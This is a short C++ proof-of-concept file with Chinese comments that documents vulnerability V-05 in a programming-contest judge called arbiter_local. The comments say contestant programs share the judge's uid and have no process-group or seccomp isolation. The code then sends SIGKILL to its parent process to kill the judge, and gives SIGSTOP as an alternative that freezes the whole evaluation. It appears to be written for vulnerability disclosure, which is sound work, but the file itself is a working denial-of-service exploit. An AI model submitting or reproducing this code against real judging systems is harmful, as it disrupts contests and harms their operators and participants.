// 漏洞编号: V-05  (无进程组隔离 / 降权失败 -> 选手进程与评测器同 uid)
// 原理: runUnderCtrl fork 后直接 execl 选手程序, 选手程序的父进程就是评测器
//       (arbiter_local); 评测器没有任何进程组/会话隔离, 也没有 seccomp,
//       因此选手程序可以直接向父进程发信号。
// 效果: SIGKILL 让评测器立即退出; SIGSTOP 可冻结评测器并挂起整场评测。
#include <csignal>
#include <unistd.h>
#include <cstdio>

int main() {
    pid_t ppid = getppid();
    std::fprintf(stderr, "[poc] parent (arbiter) pid = %d\n", ppid);

    // 破坏型演示: 杀评测器
    kill(ppid, SIGKILL);

    // 若只想冻结而非杀死, 换成:
    // kill(ppid, SIGSTOP);

    return 0;
}
